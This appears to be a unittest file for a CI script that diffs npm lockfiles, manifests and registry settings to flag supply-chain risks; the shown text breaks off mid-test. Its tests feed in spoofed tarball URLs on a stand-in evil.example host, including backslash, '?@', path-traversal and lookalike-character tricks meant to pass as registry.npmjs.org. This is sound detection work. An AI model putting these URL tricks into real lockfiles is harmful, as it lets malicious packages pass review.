"""Run with: python3 -m unittest tests.test_npm_dep_diff

scripts/npm_dep_diff.py and examples/ci/npm-dep-diff.yml: what each rule reports, what it must leave alone,
that neither runs anything the pull request names, and that the script reads a published package only from a
registry the base lists. No test reaches the internet: each package is an archive made in memory, or comes from a
server on 127.0.0.1.
"""
import ast
import base64
import copy
import gzip
import hashlib
import http.server
import importlib.util
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
SCRIPT = ROOT / "scripts" / "npm_dep_diff.py"
FIXTURES = ROOT / "tests" / "fixtures" / "npm_dep_diff"
WORKFLOW = ROOT / "examples" / "ci" / "npm-dep-diff.yml"
DEPS = ROOT / ".github" / "workflows" / "deps.yml"

_spec = importlib.util.spec_from_file_location("npm_dep_diff", SCRIPT)
diff = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(diff)

# The guard and the sandbox treat any file called .npmrc as a credential file, so these tests never make one:
# they hand the script the same text under this name instead.
NPMRC_STAND_IN = "npmrc.txt"
MISSING = object()
NPM = "https://registry.npmjs.org"
ELSEWHERE = "https://npm.elsewhere.example"
MIRROR = "https://npm.mirror.example/api/npm"


def tgz(name, version, registry=NPM):
    return "{}/{}/-/{}-{}.tgz".format(registry, name, name.rsplit("/", 1)[-1], version)


def pkg(name, version, deps=None, registry=NPM, integrity=None, resolved=None):
    entry = {"version": version, "resolved": resolved or tgz(name, version, registry),
             "integrity": integrity or "sha512-{}-{}".format(name, version)}
    if deps:
        entry["dependencies"] = deps
    return entry


def lockfile(direct, packages, version=3):
    entries = {"": {"name": "app", "version": "1.0.0", "dependencies": dict(direct)}}
    entries.update({"node_modules/" + path: copy.deepcopy(entry) for path, entry in packages.items()})
    return {"name": "app", "version": "1.0.0", "lockfileVersion": version, "requires": True, "packages": entries}


def manifest(direct, **extra):
    data = {"name": "app", "version": "1.0.0", "dependencies": dict(direct)}
    data.update(extra)
    return data


def osv(*found):
    """osv-scanner's JSON output for (name, version, advisory id, aliases) tuples."""
    return {"results": [{"source": {"path": "package-lock.json", "type": "lockfile"},
                         "packages": [{"package": {"name": n, "version": v, "ecosystem": "npm"},
                                       "vulnerabilities": [{"id": i, "aliases": list(a)}]}
                                      for n, v, i, a in found]}]}


# The project both sides start from: one direct dependency with one of its own.
DIRECT = {"express": "^4.18.0"}
PACKAGES = {"express": pkg("express", "4.18.0", {"accepts": "~1.3.8"}), "accepts": pkg("accepts", "1.3.8")}
# What lets the script read install scripts from the public registry.
LISTED = {diff.CONFIG: {"registry_mirrors": [NPM]}}


def tree(direct=None, packages=None, **files):
    direct = DIRECT if direct is None else direct
    packages = PACKAGES if packages is None else packages
    out = dict({"package.json": manifest(direct), "package-lock.json": lockfile(direct, packages)}, **LISTED)
    out.update(files)
    return out


# Where each field of a tar header starts.
TAR_FIELDS = {"mode": 100, "uid": 108, "gid": 116, "size": 124, "link": 157, "magic": 257, "devmajor": 329,
              "prefix": 345, "times": 476}
TAR_END = b"\0" * 1024


def raw(name, body="", kind="0", checksum=None, **fields):
    """One member of an archive written by hand, with no end after it, for what tarfile won't write. A field of the
    header is bytes. checksum makes that field from the header, which otherwise gets the right one."""
    name, body = (text if isinstance(text, bytes) else text.encode("utf-8") for text in (name, body))
    header = bytearray(512)
    header[:len(name)] = name
    header[156:157] = kind.encode("ascii")
    for field, value in dict({"size": b"%011o\0" % len(body), "magic": b"ustar\x00" + b"00"}, **fields).items():
        header[TAR_FIELDS[field]:TAR_FIELDS[field] + len(value)] = value
    header[148:156] = b" " * 8
    header[148:156] = checksum(header) if checksum else b"%06o\0 " % sum(header)
    return bytes(header) + body + b"\0" * (-len(body) % 512)


def record(key, value):
    """One record of a pax header, whose length counts its own digits."""
    rest = " {}={}\n".format(key, value).encode("utf-8")
    size = len(rest) + 1
    while len(str(size)) + len(rest) != size:
        size += 1
    return str(size).encode("ascii") + rest


def tar(*members, form=tarfile.PAX_FORMAT):
    """A tar archive of (name, text) members, or of ready-made TarInfo ones, not compressed."""
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w", format=form, encoding="utf-8") as archive:
        for member in members:
            if isinstance(member, tarfile.TarInfo):
                archive.addfile(member)
                continue
            name, text = member
            info, content = tarfile.TarInfo(name), text.encode("utf-8")
            info.size = len(content)
            archive.addfile(info, io.BytesIO(content))
    return out.getvalue()


def published(scripts=None, *more):
    """A published package's bytes, with these scripts in its package.json and any other members after it."""
    package = {"name": "x", "version": "1.0.0"}
    if scripts is not None:
        package["scripts"] = scripts
    return gzip.compress(tar(("package/package.json", json.dumps(package)), *more))


class Case(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.served = {}  # {URL: its scripts, its bytes, or the exception it ends in}. Any other has no scripts.
        self.requested, self.hashes = [], []

    def serve(self, url, _deadline):
        """Stands in for the script's download."""
        self.requested.append(url)
        answer = self.served.get(url, {})
        if isinstance(answer, Exception):
            raise answer
        return answer if isinstance(answer, bytes) else published(answer)

    def matches(self, _digests, integrity):
        """Stands in for check_integrity, since the hashes in these lockfiles are made up."""
        self.hashes.append(integrity)

    def write_side(self, side, files, scan):
        folder = self.dir / side
        folder.mkdir()
        for name, content in files.items():
            path = folder / name
            path.parent.mkdir(parents=True, exist_ok=True)
            if isinstance(content, bytes):
                path.write_bytes(content)
            else:
                path.write_text(content if isinstance(content, str) else json.dumps(content), encoding="utf-8")
        target = self.dir / ("osv-" + side + ".json")
        if scan is MISSING:
            return
        if scan is None and "package-lock.json" in files:
            scan = osv()
        if scan is not None:
            target.write_text(scan if isinstance(scan, str) else json.dumps(scan))

    def compare(self, base, head, osv_base=None, osv_head=None):
        """Write both trees and their scans, run the comparison, and return (report, summary)."""
        self.write_side("base", base, osv_base)
        self.write_side("head", head, osv_head)
        out, summary = self.dir / "report.json", self.dir / "summary.md"
        with mock.patch.object(diff, "download", self.serve), mock.patch.object(diff, "check_integrity", self.matches):
            code = diff.run(str(self.dir / "base"), str(self.dir / "head"), str(self.dir / "osv-base.json"),
                            str(self.dir / "osv-head.json"), str(out), str(summary), npmrc_name=NPMRC_STAND_IN)
        self.assertEqual(code, 0)
        return json.loads(out.read_text()), summary.read_text()

    def arguments(self):
        return ["--base", str(self.dir / "base"), "--head", str(self.dir / "head"),
                "--osv-base", str(self.dir / "osv-base.json"), "--osv-head", str(self.dir / "osv-head.json"),
                "--out", str(self.dir / "report.json"), "--summary", str(self.dir / "summary.md")]

    def written(self):
        return json.loads((self.dir / "report.json").read_text()), (self.dir / "summary.md").read_text()

    def cli(self):
        """Only for sides with no package to read: a process of its own would ask the real registry."""
        result = subprocess.run([sys.executable, str(SCRIPT)] + self.arguments(), capture_output=True, text=True,
                                timeout=60)
        return (result,) + self.written()

    def main(self):
        """The command line in this process, so its downloads can be stood in for."""
        with mock.patch.object(diff, "download", self.serve), mock.patch.object(diff, "check_integrity", self.matches):
            self.assertEqual(diff.main(self.arguments()), 0)
        return self.written()

    @staticmethod
    def of(report, rule):
        return [f for f in report["findings"] if f["rule"] == rule]

    @staticmethod
    def rules(report):
        return sorted({f["rule"] for f in report["findings"]})


class PackagesAddedRemovedAndBumped(Case):
    def test_an_unchanged_project_has_no_findings(self):
        report, summary = self.compare(tree(), tree())
        self.assertEqual(report, {"version": 1, "findings": []})
        self.assertIn("No change", summary)

    def test_an_added_indirect_package_names_the_direct_dependency_that_brought_it(self):
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.9", {"negotiator": "0.6.3"}),
                    negotiator=pkg("negotiator", "0.6.3"))
        report, summary = self.compare(tree(), tree(packages=head))
        self.assertEqual(self.of(report, "NPM-ADDED"), [{"rule": "NPM-ADDED", "package": "negotiator",
                                               "detail": "added at 0.6.3", "via": ["express"]}])
        self.assertIn("(via `express`)", summary)

    def test_via_follows_node_resolution_through_nested_copies(self):
        direct = {"a": "^1.0.0", "b": "^1.0.0"}
        base = {"a": pkg("a", "1.0.0"), "b": pkg("b", "1.0.0")}
        head = {"a": pkg("a", "1.0.0", {"debug": "^2.6.0"}), "a/node_modules/debug": pkg("debug", "2.6.9"),
                "b": pkg("b", "1.0.0", {"debug": "^4.3.0"}), "debug": pkg("debug", "4.3.4")}
        report, _ = self.compare(tree(direct, base), tree(direct, head))
        self.assertEqual(self.of(report, "NPM-ADDED"), [{"rule": "NPM-ADDED", "package": "debug",
                                                         "detail": "added at 2.6.9, 4.3.4", "via": ["a", "b"]}])

    def test_a_direct_dependency_has_no_via(self):
        direct = dict(DIRECT, lodash="^4.17.21")
        report, _ = self.compare(tree(), tree(direct, dict(PACKAGES, lodash=pkg("lodash", "4.17.21"))))
        self.assertEqual(report["findings"], [{"rule": "NPM-ADDED", "package": "lodash",
                                               "detail": "added at 4.17.21"}])

    def test_a_removed_package_names_what_brought_it_in_on_the_base(self):
        head = {"express": pkg("express", "4.18.0")}
        report, _ = self.compare(tree(), tree(packages=head))
        self.assertEqual(self.of(report, "NPM-REMOVED"), [{"rule": "NPM-REMOVED", "package": "accepts",
                                                           "detail": "removed, was 1.3.8", "via": ["express"]}])

    def test_a_version_bump_with_a_new_hash_is_a_version_change_and_nothing_else(self):
        report, _ = self.compare(tree(), tree(packages=dict(PACKAGES, accepts=pkg("accepts", "1.3.9"))))
        self.assertEqual(report["findings"], [{"rule": "NPM-VERSION", "package": "accepts",
                                               "detail": "1.3.8 to 1.3.9", "via": ["express"]}])


class Sources(Case):
    def test_a_new_hash_on_an_unchanged_version_is_reported(self):
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.8", integrity="sha512-swapped"))
        report, _ = self.compare(tree(), tree(packages=head))
        self.assertEqual(self.rules(report), ["NPM-INTEGRITY-CHANGED"])
        self.assertEqual([f["package"] for f in report["findings"]], ["accepts"])

    def test_a_new_url_on_the_same_version_is_reported_and_its_sibling_isnt(self):
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.8", registry=ELSEWHERE))
        report, _ = self.compare(tree(), tree(packages=head))
        self.assertEqual(self.rules(report), ["NPM-SOURCE-CHANGED"])
        found = self.of(report, "NPM-SOURCE-CHANGED")
        self.assertEqual([f["package"] for f in found], ["accepts"])
        self.assertIn(tgz("accepts", "1.3.8", ELSEWHERE), found[0]["detail"])

    def test_a_bump_to_another_registry_is_reported(self):
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.9", registry=ELSEWHERE))
        report, _ = self.compare(tree(), tree(packages=head))
        self.assertEqual(self.rules(report), ["NPM-INSTALL-SCRIPT", "NPM-SOURCE-CHANGED", "NPM-VERSION"])
        self.assertEqual([f["status"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["unknown"])
        self.assertEqual(self.of(report, "NPM-SOURCE-CHANGED")[0]["detail"],
                         "now from {}, was {}".format(ELSEWHERE, NPM))

    def test_a_url_spelled_differently_isnt_a_change(self):
        respelled = "HTTPS://Registry.NPMJS.org:443/accepts/-/accepts-1.3.8.tgz/"
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.8", resolved=respelled))
        report, _ = self.compare(tree(), tree(packages=head))
        self.assertEqual(report["findings"], [])

    def test_urls_are_canonicalised(self):
        userinfo = ":".join(["someone", "pw"])  # built, so a secret scan doesn't read it as a credential
        self.assertEqual(diff.canonical("HTTPS://" + userinfo + "@Registry.Example.COM:443/a/b/"),
                         "https://registry.example.com/a/b")
        self.assertEqual(diff.canonical("http://host.example:80/x"), "http://host.example/x")
        self.assertEqual(diff.canonical("https://host.example:8443/x"), "https://host.example:8443/x")
        self.assertEqual(diff.canonical("HTTPS://NPM.Mirror.example/api/npm/accepts/-/accepts-1.3.8.tgz", [MIRROR]),
                         tgz("accepts", "1.3.8"))
        self.assertEqual(diff.canonical("https://npm.mirror.example/api/npmx/a", [MIRROR]),
                         "https://npm.mirror.example/api/npmx/a")

    def test_a_mirror_the_base_approves_isnt_a_change(self):
        config = {diff.CONFIG: {"registry_mirrors": [MIRROR + "/"]}}
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.8", registry=MIRROR))
        report, _ = self.compare(tree(**config), tree(packages=head, **config))
        self.assertEqual(report["findings"], [])

    def test_a_mirror_only_the_head_approves_is_reported(self):
        config = {diff.CONFIG: {"registry_mirrors": [MIRROR]}}
        head = dict(PACKAGES, accepts=pkg("accepts", "1.3.8", registry=MIRROR))
        report, _ = self.compare(tree(), tree(packages=head, **config))
        self.assertEqual([f["package"] for f in self.of(report, "NPM-SOURCE-CHANGED")], ["accepts"])
        self.assertEqual([f["package"] for f in self.of(report, "NPM-REGISTRY-CONFIG")], [diff.CONFIG])

    def test_a_git_dependency_the_pull_request_adds_is_reported_without_its_user(self):
        source = "git+ssh://git@github.com/someone/left-pad.git#0123456789abcdef"
        direct = dict(DIRECT, **{"left-pad": "github:someone/left-pad"})
        head = dict(PACKAGES, **{"left-pad": {"version": "1.3.0", "resolved": source}})
        report, _ = self.compare(tree(), tree(direct, head))
        self.assertEqual(self.of(report, "NPM-GIT-OR-URL"), [{
            "rule": "NPM-GIT-OR-URL", "package": "left-pad",
            "detail": "dependencies in package.json takes it from git: github:someone/left-pad"}, {
            "rule": "NPM-GIT-OR-URL", "package": "left-pad",
            "detail": "taken from git: git+ssh://github.com/someone/left-pad.git#0123456789abcdef"}])

    def test_a_tarball_url_the_pull_request_adds_is_reported(self):
        source = "https://files.example.com/thing-1.0.0.tgz"
        direct = dict(DIRECT, thing=source)
        report, _ = self.compare(tree(), tree(direct, dict(PACKAGES, thing=pkg("thing", "1.0.0", resolved=source))))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                         ["dependencies in package.json takes it from a URL: " + source,
                          "taken from a tarball URL: " + source])

    def test_a_git_dependency_already_on_the_base_isnt_reported(self):
        direct = dict(DIRECT, **{"left-pad": "github:someone/left-pad"})
        packages = dict(PACKAGES, **{"left-pad": {"version": "1.3.0",
                                                  "resolved": "git+ssh://git@github.com/someone/left-pad.git#abc"}})
        report, _ = self.compare(tree(direct, packages), tree(direct, packages))
        self.assertEqual(report["findings"], [])


class Advisories(Case):
    def test_only_an_advisory_the_pull_request_brings_in_is_reported(self):
        old = ("express", "4.18.0", "GHSA-old0-0000-0000", ["CVE-2024-0001"])
        new = ("accepts", "1.3.8", "GHSA-new0-0000-0000", [])
        report, _ = self.compare(tree(), tree(), osv_base=osv(old), osv_head=osv(old, new))
        self.assertEqual(self.of(report, "NPM-OSV-NEW"), [{
            "rule": "NPM-OSV-NEW", "package": "accepts",
            "detail": "new advisory GHSA-new0-0000-0000 on 1.3.8", "via": ["express"]}])

    def test_an_advisory_known_by_an_alias_on_the_base_isnt_new(self):
        report, _ = self.compare(tree(), tree(),
                                 osv_base=osv(("accepts", "1.3.8", "GHSA-aaaa-0000-0000", ["CVE-2024-0002"])),
                                 osv_head=osv(("accepts", "1.3.8", "CVE-2024-0002", ["GHSA-aaaa-0000-0000"])))
        self.assertEqual(report["findings"], [])

    def test_a_malicious_package_advisory_says_so(self):
        report, _ = self.compare(tree(), tree(), osv_head=osv(("accepts", "1.3.8", "MAL-2026-1", [])))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-OSV-NEW")],
                         ["new malicious-package advisory MAL-2026-1 on 1.3.8"])

    def test_a_missing_scan_is_an_input_error_not_silence(self):
        report, _ = self.compare(tree(), tree(), osv_head=MISSING)
        self.assertEqual(self.rules(report), ["NPM-INPUT-ERROR"])
        self.assertIn("osv-scanner", report["findings"][0]["detail"])

    def test_a_project_that_adds_its_first_lockfile_needs_no_base_scan(self):
        base = dict({"package.json": manifest({})}, **LISTED)
        report, _ = self.compare(base, tree(), osv_head=osv(("accepts", "1.3.8", "GHSA-new1-0000-0000", [])))
        self.assertEqual(self.rules(report), ["NPM-ADDED", "NPM-OSV-NEW"])


class RegistrySettings(Case):
    def test_npmrc_changes_name_their_keys_and_never_a_value(self):
        token = "-".join(["not", "a", "real", "token", "4821"])
        base = "registry=https://registry.npmjs.org/\n"
        head = "registry=https://npm.elsewhere.example/\n//npm.elsewhere.example/:_authToken=" + token + "\n"
        report, summary = self.compare(tree(**{NPMRC_STAND_IN: base}), tree(**{NPMRC_STAND_IN: head}))
        written = json.dumps(report)
        for text in (written, summary):
            self.assertNotIn(token, text)
            self.assertNotIn("https://npm.elsewhere.example", text)
        self.assertEqual(sorted(f["detail"] for f in self.of(report, "NPM-REGISTRY-CONFIG")),
                         ["setting //npm.elsewhere.example/:_authToken added", "setting registry changed"])
        self.assertEqual({f["package"] for f in report["findings"]}, {"." + "npmrc"})

    def test_a_line_without_a_key_is_counted_and_not_shown(self):
        report, summary = self.compare(tree(), tree(**{NPMRC_STAND_IN: "bare-line-value-7731\n"}))
        self.assertNotIn("bare-line-value-7731", json.dumps(report) + summary)
        self.assertEqual([f["detail"] for f in report["findings"]], ["the setting on line 1 added"])

    def test_the_script_reads_the_real_npmrc_name(self):
        self.assertEqual(diff.NPMRC, "." + "npmrc")

    def test_a_changed_publish_registry_is_reported(self):
        head = tree()
        head["package.json"] = manifest(DIRECT, publishConfig={"registry": "https://npm.elsewhere.example/"})
        report, _ = self.compare(tree(), head)
        self.assertEqual(self.of(report, "NPM-REGISTRY-CONFIG"), [{
            "rule": "NPM-REGISTRY-CONFIG", "package": "package.json",
            "detail": "publishConfig.registry changed to https://npm.elsewhere.example, was none"}])


class ManifestAndLockfile(Case):
    def test_a_package_json_change_with_no_lockfile_change(self):
        head = tree()
        head["package.json"] = manifest({"express": "^4.19.0"})
        report, _ = self.compare(tree(), head)
        self.assertEqual(self.of(report, "NPM-MANIFEST-WITHOUT-LOCK"), [{
            "rule": "NPM-MANIFEST-WITHOUT-LOCK", "package": "express",
            "detail": "dependencies changed in package.json from ^4.18.0 to ^4.19.0, "
                      "and package-lock.json didn't change to match"}])
        self.assertEqual(self.of(report, "NPM-LOCK-WITHOUT-MANIFEST"), [])

    def test_a_lockfile_change_with_no_package_json_change(self):
        head = tree({"express": "^4.19.0"})
        head["package.json"] = manifest(DIRECT)
        report, _ = self.compare(tree(), head)
        self.assertEqual([f["package"] for f in self.of(report, "NPM-LOCK-WITHOUT-MANIFEST")], ["express"])
        self.assertEqual(self.of(report, "NPM-MANIFEST-WITHOUT-LOCK"), [])

    def test_a_change_made_in_both_is_neither(self):
        head = dict(PACKAGES, express=pkg("express", "4.19.0", {"accepts": "~1.3.8"}))
        report, _ = self.compare(tree(), tree({"express": "^4.19.0"}, head))
        self.assertEqual(self.rules(report), ["NPM-VERSION"])

    def test_a_package_in_dependencies_and_optional_dependencies(self):
        """npm drops it from the lockfile's dependencies, so the two files differ and agree."""
        base, head = tree(), tree()
        for side, spec in ((base, "^4.18.0"), (head, "^4")):
            side["package.json"] = manifest({"express": spec}, optionalDependencies={"express": spec})
            side["package-lock.json"]["packages"][""] = {"name": "app", "optionalDependencies": {"express": spec}}
        report, _ = self.compare(base, head)
        self.assertEqual(report["findings"], [])

    def test_a_git_dependency_moved_to_another_section_isnt_a_new_source(self):
        spec = "github:a/b"
        entry = {"version": "1.0.0", "resolved": "git+ssh://git@github.com/a/b.git#abc"}
        base, head = tree({"b": spec}, {"b": entry}), tree({}, {"b": entry})
        head["package.json"]["devDependencies"] = {"b": spec}
        head["package-lock.json"]["packages"][""]["devDependencies"] = {"b": spec}
        report, _ = self.compare(base, head)
        self.assertEqual(report["findings"], [])

    def test_lockfile_version_1_is_reported_rather_than_guessed(self):
        head = tree()
        head["package-lock.json"] = {"name": "app", "lockfileVersion": 1, "dependencies": {}}
        report, _ = self.compare(tree(), head)
        self.assertEqual(self.rules(report), ["NPM-LOCK-UNSUPPORTED"])


class Inputs(Case):
    def test_malformed_json_is_an_input_error_and_exit_0(self):
        self.write_side("base", tree(), None)
        self.write_side("head", tree(**{"package-lock.json": "{not json"}), None)
        result, report, _ = self.cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn({"rule": "NPM-INPUT-ERROR", "package": "head/package-lock.json",
                       "detail": "head/package-lock.json isn't valid JSON"}, report["findings"])
        self.assertEqual(self.of(report, "NPM-REMOVED"), [])

    def test_a_symlinked_file_in_head_isnt_followed(self):
        outside = self.dir / "outside.json"
        outside.write_text(json.dumps(manifest({"from-outside-the-tree": "1.0.0"})))
        self.write_side("base", tree(), None)
        self.write_side("head", {"package-lock.json": lockfile(DIRECT, PACKAGES)}, None)
        try:
            os.symlink(str(outside), str(self.dir / "head" / "package.json"))
        except (OSError, NotImplementedError):
            self.skipTest("this system can't make a symlink")
        result, report, summary = self.cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("head/package.json is a symlink, so it wasn't read",
                      [f["detail"] for f in report["findings"]])
        self.assertNotIn("from-outside-the-tree", json.dumps(report) + summary)

    def test_the_fixture_pull_request_end_to_end(self):
        # The fixtures' lockfiles are named lockfile.json, so the loop's lockfile check, osv-scanner and
        # Dependabot don't take them for this repo's own. The copies get the name the script reads.
        for side in ("base", "head"):
            (self.dir / side).mkdir()
            for stored, name in (("package.json", "package.json"), ("lockfile.json", "package-lock.json")):
                (self.dir / side / name).write_text((FIXTURES / side / stored).read_text())
            (self.dir / side / diff.CONFIG).write_text(json.dumps(LISTED[diff.CONFIG]))
            scan = "osv-" + side + ".json"
            (self.dir / scan).write_text((FIXTURES / scan).read_text())
        report, summary = self.main()
        self.assertEqual(report["version"], 1)
        self.assertEqual([(f["rule"], f["package"]) for f in report["findings"]], [
            ("NPM-OSV-NEW", "body-parser"),
            ("NPM-GIT-OR-URL", "left-pad"),  # package.json's branch or tag, and the lockfile's commit
            ("NPM-GIT-OR-URL", "left-pad"),
            ("NPM-INSTALL-SCRIPT", "left-pad"),  # from git, so unknown, and after every other warning
            ("NPM-ADDED", "body-parser"),
            ("NPM-ADDED", "left-pad"),
            ("NPM-VERSION", "express"),
        ])
        self.assertEqual(report["findings"][3]["status"], "unknown")
        self.assertEqual(self.requested, [tgz("body-parser", "1.20.0"), tgz("express", "4.19.0"), tgz("express", "4.18.0")])
        self.assertIn("malicious-package advisory", report["findings"][0]["detail"])
        self.assertTrue(summary.startswith("### npm dependency changes\n"))


class HidingAChange(Case):
    """Ways a pull request could make a dangerous change read as an ordinary one, or as none (#1036's review)."""

    BUMP = {"express": pkg("express", "4.18.1", {"accepts": "~1.3.8"}), "accepts": pkg("accepts", "1.3.8")}

    def bumped(self, **entry):
        return tree(packages=dict(self.BUMP, express=dict(self.BUMP["express"], **entry)))

    def unexpected(self, resolved):
        report, summary = self.compare(tree(), self.bumped(resolved=resolved))
        self.assertEqual([f["package"] for f in self.of(report, "NPM-SOURCE-UNEXPECTED")], ["express"], report)
        return self.of(report, "NPM-SOURCE-UNEXPECTED")[0]["detail"], summary

    def test_another_packages_tarball(self):
        detail, _ = self.unexpected(tgz("evil", "1.0.0"))
        self.assertEqual(detail, "says it's express 4.18.1, and its tarball is " + tgz("evil", "1.0.0"))

    def test_another_versions_tarball(self):
        self.unexpected(tgz("express", "4.0.0"))

    def test_a_backslash_that_npm_reads_as_a_slash(self):
        detail, summary = self.unexpected("https://evil.example\\@registry.npmjs.org/express/-/express-4.18.1.tgz")
        self.assertIn("evil.example", detail)
        self.assertIn("evil.example", summary)

    def test_spellings_tools_read_differently(self):
        good = tgz("express", "4.18.1")
        self.assertEqual(diff.source_of({"version": "4.18.1", "resolved": good}, "express", []), ("registry", NPM))
        for url in ("https:/evil.example/x.tgz", "https:evil.example/x.tgz", "https:///evil.example/x.tgz",
                    "https://registry.npmjs.org/a/../../express/-/express-4.18.1.tgz",
                    "https://registry.npmjs.org/%2e%2E/express/-/express-4.18.1.tgz",
                    "https://evil.example\\@registry.npmjs.org/express/-/express-4.18.1.tgz", " " + good, good + "\n", good.replace("npmjs.org", "npmjs.or\uff47")):
            with self.subTest(url=url):
                self.assertEqual(diff.source_of({"version": "4.18.1", "resolved": url}, "express", [])[0], "odd")
                self.assertEqual(diff.canonical(url, [NPM]), url)

    def test_a_source_that_isnt_text(self):
        self.assertEqual(diff.source_of({"version": "1.0.0", "resolved": ["x"]}, "x", [])[0], "odd")

    def test_a_path_out_of_an_approved_mirror(self):
        config = {diff.CONFIG: {"registry_mirrors": [MIRROR]}}
        head = self.bumped(resolved=MIRROR + "/../other/express/-/express-4.18.1.tgz")
        head.update(config)
        report, _ = self.compare(tree(**config), head)
        self.assertEqual(len(self.of(report, "NPM-SOURCE-UNEXPECTED")), 1)

    def test_a_url_with_a_registrys_path_in_its_fragment(self):
        report, _ = self.compare(tree(), self.bumped(resolved="https://evil.example/x.tgz#/-/"))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                         ["taken from a tarball URL: https://evil.example/x.tgz#/-/"])

    def test_a_registry_tarball_named_in_package_json_is_still_a_url(self):
        head = tree()
        head["package.json"] = manifest(dict(DIRECT, thing=tgz("evil", "1.0.0")))
        report, _ = self.compare(tree(), head)
        self.assertEqual([f["package"] for f in self.of(report, "NPM-GIT-OR-URL")], ["thing"])

    def test_a_local_tarball(self):
        head = dict(PACKAGES, thing={"version": "1.0.0", "resolved": "file:thing.tgz"})
        report, _ = self.compare(tree(), tree(dict(DIRECT, thing="file:thing.tgz"), head))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                         ["dependencies in package.json takes it from a local path: file:thing.tgz",
                          "taken from a local file: file:thing.tgz"])

    def test_a_bare_tarball_name_or_a_url_that_looks_like_the_registrys(self):
        for spec in ("express.tgz", "^4.17.0-0.tgz", "https://evil.example?@registry.npmjs.org/express/-/express-4.18.0.tgz"):
            for where in ("project", "workspace", "package"):
                with self.subTest(spec=spec, where=where):
                    self.setUp()
                    sides = []
                    for express, accepts in (("^4.18.0", "~1.3.8"), (spec, spec)):
                        direct = {"express": express if where == "project" else "^4.18.0"}
                        side = tree(direct)
                        entries = side["package-lock.json"]["packages"] = dict(side["package-lock.json"]["packages"])
                        entries["packages/web"] = {"dependencies": {"express": express} if where == "workspace" else {}}
                        if where == "package":
                            entries["node_modules/express"] = dict(PACKAGES["express"], dependencies={"accepts": accepts})
                        sides.append(side)
                    report, _ = self.compare(*sides)
                    found = self.of(report, "NPM-GIT-OR-URL")
                    self.assertEqual([f["package"] for f in found], ["accepts" if where == "package" else "express"])
                    self.assertTrue(found[0]["detail"].endswith(": " + spec), found)

    def test_a_workspace_asking_for_what_the_project_asks_for_is_named(self):
        sides = []
        for spec in ("^4.18.0", "evil/express"):
            side = tree({"express": spec})
            side["package-lock.json"]["packages"]["packages/web"] = {"dependencies": {"express": spec}}
            sides.append(side)
        report, _ = self.compare(*sides)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                         ["dependencies in package.json takes it from git: evil/express",
                          "packages/web asks for it from git: evil/express"])

    def test_what_package_json_overrides(self):
        def said(was, now):
            self.setUp()
            report, _ = self.compare(dict(tree(), **{"package.json": manifest(DIRECT, **was)}),
                                     dict(tree(), **{"package.json": manifest(DIRECT, **now)}))
            return [(f["rule"], f["detail"].split(", and the")[0]) for f in report["findings"]]
        rule, evil = "NPM-MANIFEST-WITHOUT-LOCK", {"accepts": "https://evil.example/a.tgz"}
        self.assertEqual(said({}, {"overrides": evil}),
                         [(rule, 'overrides changed from none to {"accepts": "https://evil.example/a.tgz"}')])
        self.assertEqual(said({"overrides": evil}, {}),
                         [(rule, 'overrides changed from {"accepts": "https://evil.example/a.tgz"} to none')])
        self.assertEqual(said({}, {"allowScripts": {"a": True}}), [(rule, 'allowScripts changed from none to {"a": true}')])
        self.assertEqual(said({"overrides": evil}, {"overrides": evil}), [])
        self.assertEqual(len(said({"overrides": {"x@^1": "1.1.0", "x@1.2.0": "1.0.0"}},
                                  {"overrides": {"x@1.2.0": "1.0.0", "x@^1": "1.1.0"}})), 1)  # npm takes the first that fits
        self.assertEqual(said({}, {"overrides": {}}), [])
        self.assertEqual(len(said({"allowScripts": {"a": False}}, {"allowScripts": {"a": 0}})), 1)

    def test_false_and_0_arent_the_same_file(self):
        head = dict(tree(), **{"package.json": manifest(DIRECT, private=0)})
        _, summary = self.compare(dict(tree(), **{"package.json": manifest(DIRECT, private=False)}), head)
        self.assertNotIn("No change", summary)

    def test_a_peer_npm_looks_for_outside_the_package(self):
        for section, count in (("peerDependencies", 1), ("dependencies", 0)):
            packages = {"node_modules/a": {"version": "1.0.0", section: {"b": "^1.0.0"}},
                        "node_modules/a/node_modules/b": pkg("b", "1.0.0")}
            self.assertEqual(len(list(diff.unmet_needs(packages, diff.Steps()))), count, section)
            packages.update({"node_modules/a/node_modules/b": {"resolved": "b", "link": True}, "b": {"version": "1.0.0"}})
            self.assertEqual(len(list(diff.unmet_needs(packages, diff.Steps()))), count, section)

    def test_a_peer_thats_also_a_dependency_is_the_dependency(self):
        # As ajv-formats and vitest have it, with a nested copy of their own.
        for section, count in (("dependencies", 0), ("optionalDependencies", 0), ("devDependencies", 1)):
            packages = {"node_modules/a": {"version": "1.0.0", "peerDependencies": {"b": "^9.0.0"}, section: {"b": "^1.0.0"}},
                        "node_modules/a/node_modules/b": pkg("b", "1.0.0")}
            self.assertEqual(len([spec for _w, _n, spec, _h in diff.unmet_needs(packages, diff.Steps()) if spec == "^9.0.0"]),
                             count, section)
        project = {"": {"peerDependencies": {"b": "^9.0.0"}, "dependencies": {"b": "^1.0.0"}}, "node_modules/b": pkg("b", "1.0.0")}
        self.assertEqual(len(list(diff.unmet_needs(project, diff.Steps()))), 1)

    def test_a_workspace_the_pull_request_removes(self):
        def removed(**entry):
            self.setUp()
            sides = [tree(), tree()]
            base, head = (side["package-lock.json"]["packages"] for side in sides)
